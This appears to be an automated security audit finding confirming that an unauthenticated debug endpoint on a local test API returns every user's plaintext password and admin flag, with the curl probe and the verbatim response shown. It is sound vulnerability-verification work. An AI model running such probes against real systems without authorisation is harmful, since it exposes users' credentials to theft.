# H2 Independent Audit — excessive-data-exposure on GET /users/v1/_debug

**Hypothesis:** GET /users/v1/_debug is unauthenticated and returns full internal user records including plaintext passwords and admin flags.

**Auditor method:** Independent raw HTTP probe. No verifier evidence consulted. No auth headers, cookies, or tokens supplied.

## Reproduction

```bash
curl -sS -i "http://localhost:5300/users/v1/_debug"
```

## Observed response

- **Status:** `HTTP/1.1 200 OK`
- **Content-Type:** `application/json`
- **Auth required:** none (request sent with no `Authorization`, `Cookie`, or other credentials)

Response body (verbatim):

```json
{
  "users": [
    {
      "admin": false,
      "email": "mail1@mail.com",
      "password": "pass1",
      "username": "name1"
    },
    {
      "admin": false,
      "email": "mail2@mail.com",
      "password": "pass2",
      "username": "name2"
    },
    {
      "admin": true,
      "email": "admin@mail.com",
      "password": "pass1",
      "username": "admin"
    }
  ]
}
```

## Success criteria (auditor-defined)

1. Endpoint reachable without authentication → **met** (200, no challenge/401/403).
2. Response includes sensitive fields beyond a public profile → **met**:
   - plaintext `password` for every user
   - `admin` boolean flags
   - emails and usernames

## Verdict

**audited-confirmed.** Unauthenticated callers receive the full internal user table, including credentials and privilege flags. This is clear excessive data exposure.
